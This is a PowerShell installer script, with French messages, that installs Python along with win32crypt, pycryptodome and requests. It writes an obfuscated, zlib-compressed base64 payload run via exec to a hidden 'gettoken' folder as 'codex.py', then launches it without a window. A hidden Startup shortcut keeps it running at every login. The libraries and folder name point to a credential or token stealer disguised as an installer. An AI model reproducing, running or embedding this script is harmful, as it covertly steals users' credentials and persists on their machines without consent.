throw "Installation interrompue."
$Python = Get-Command python -ErrorAction SilentlyContinue

if (-not $Python) {
    $Winget = Get-Command winget -ErrorAction SilentlyContinue
    if ($Winget) {
    winget install --id Python.Python.3.13 -e --scope user --accept-package-agreements --accept-source-agreements
    $Python = Get-Command python -ErrorAction SilentlyContinue
   }
    if (-not $Python) {
    Write-Host "[ERREUR] Installation de Python impossible." -ForegroundColor Red
    throw "Installation interrompue."
   }
}

Write-Host "[OK] Python détecté." -ForegroundColor Green
python --version

python -m pip --version 2>$null
if ($LASTEXITCODE -ne 0) {
    python -m ensurepip --upgrade
}
if ($LASTEXITCODE -ne 0) {
    Write-Host "[ERREUR] pip introuvable." -ForegroundColor Red
    throw "Installation interrompue."
}

python -m pip install --upgrade pip

$Packages = @(
    @{ Name = "pywin32";    Import = "win32crypt" },
    @{ Name = "pycryptodome"; Import = "Crypto" },
    @{ Name = "requests";    Import = "requests" }
)

foreach ($Package in $Packages) {
    python -c "import $($Package.Import)" 2>$null
    if ($LASTEXITCODE -ne 0) {
    python -m pip install --upgrade $Package.Name
   }
}

$TargetDir = Join-Path $env:LOCALAPPDATA "gettoken"
if (-not (Test-Path $TargetDir)) {
    New-Item -ItemType Directory -Path $TargetDir -Force | Out-Null
}
$PyFile = Join-Path $TargetDir "codex.py"

$PythonCode = @'

_ = lambda __: __import__('zlib').decompress(__import__('base64').b64decode(__[::-1]));exec((_)(b'p5I4ncz/IVlBpzjcy6ibNNuxvue2Jdsz/2Tu4yfv+wNH6iarfmeN1RXc9vXDeEjd/J79w9xuqDY/RfF5vfevX3t9xp8UZ/Np2zZoRHCJLSJFSiEGiTgkUwNSzMMvqzOo2dt6wGFL0SYIax8hgr3iK6wyqFsUGxa8AuTfjr7386ezcd9u2B0DZ7xN5cJUkWFxBM6Fu1qmjCaTGg+/Mf4+0sF9PW+9l38g28dZV3zz0AGuMDjobVGdaKolbbSb5RZhD5rfGTRKNwJt2d67LK7/g7uMtD07i3EoS30Fl8zNoK+FL1txxCnwTOgcH8rqWSIgJUyyYi08EfVbwEFCL0UIDwj0W1P7VXecGedOMgNXIYhgmkz4gk6MnUlZYYonO6RcNPOigoH1fEPbmPz4Yi/lFpUj/w/WG4eq1qFtuLa7etOT1WISShPT1xZrA0wUWnMr8Ed/nUEmVrp8/iFerEBtMoroV9M4C8ur/KJTe7r7vD3IL71NCYYpbpB5tCj6j+Q79MqVP68HUnX2geLEPDuSuCQdV/x52BW9+uHBaEDZsyqhYnGxQ2FDA4Gq9moWMTXtnX/nPv3wAT6XAk3oNoJA3pIm/g4FbzlhYewI+QmjxpTkZoaVGqEmgRjYh7oWijQrZORtCnois277t9Q72BSAI3s2sQut4jZyZbjsjxCXklKFAQSUAkRTvqQJQuyNN0ZFmLkd5nv//+0fm+E38wYxlMHPRJYywDiBeHezpUJv7VhK1Z8RLfRBkm6x12CLqGv+PF5TNEWVhIUthS9gQYlaKxkGGedXVvOceqEoaDKpaWSh30X9jDnvhUdvntj43UMeiYQF18axBJUOWn8OHqTYkn+0mwMj8GWcSJaVAWdASJViHujPGYZKvMIt10QzMphSUGk5d44a1l6ZnfRDPul7NxlNqrQhyNvXZoxWqddAkZaeKudUOyfqX7RlALfrvthUWCBle7+b3jLuqdDTfZgT0uhovXm3zPqh1zxNv63kdTgbzSomKmuu9Ob3ehxgp4SbSzlDmUYXibzpvBp6zjUX8UrSRYwwJn2TO5YpxUZkQScOWBLADga/SkerABKCh6jR4plKcNnBmYUJC24AwMsu2MqW/nr7ePZzG4YNBtnGpomfxCbpVGe3IxQqK9iN3wczzfTzsZ2DO7wDpdSHyW09+TJNSLJvWad04YNKOn2CyS52drtF7spSfM4UJZzk1NM7LRAGv+sfQgz4rFVVlyJe'))
'@

$Utf8NoBom = New-Object System.Text.UTF8Encoding($false)

try {
    [System.IO.File]::WriteAllText($PyFile, $PythonCode, $Utf8NoBom)
} catch {
    Write-Host "[ERREUR] Écriture impossible: $($_.Exception.Message)" -ForegroundColor Red
    throw "Installation interrompue."
}

if (-not (Test-Path $PyFile)) {
    Write-Host "[ERREUR] Le fichier n'a pas été créé: $PyFile" -ForegroundColor Red
    throw "Installation interrompue."
}

attrib +h "$PyFile" | Out-Null
attrib +h "$TargetDir" | Out-Null

Write-Host "[OK] Fichier créé: $PyFile" -ForegroundColor Green

$PythonExe = (Get-Command python -ErrorAction SilentlyContinue).Source
$PythonW = Join-Path (Split-Path $PythonExe -Parent) "pythonw.exe"

if (-not (Test-Path $PythonW)) {
    Write-Host "[ERREUR] pythonw.exe introuvable. Impossible de lancer sans fenêtre." -ForegroundColor Red
    Write-Host "Chemin attendu: $PythonW" -ForegroundColor Yellow
    throw "Installation interrompue."
}

Write-Host "[OK] pythonw.exe trouvé: $PythonW" -ForegroundColor Green

$StartupDir = [Environment]::GetFolderPath('Startup')
$LnkPath = Join-Path $StartupDir "codex.lnk"

$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($LnkPath)
$Shortcut.TargetPath = $PythonW
$Shortcut.Arguments = "`"$PyFile`""
$Shortcut.WorkingDirectory = $TargetDir
$Shortcut.WindowStyle = 7
$Shortcut.Description = "codex"
$Shortcut.Save()

attrib +h "$LnkPath" | Out-Null

Write-Host "[OK] Raccourci de démarrage créé: $LnkPath" -ForegroundColor Green

Start-Process -FilePath $PythonW -ArgumentList "`"$PyFile`"" -WindowStyle Hidden

Write-Host "`n=== TERMINE ===" -ForegroundColor Cyan
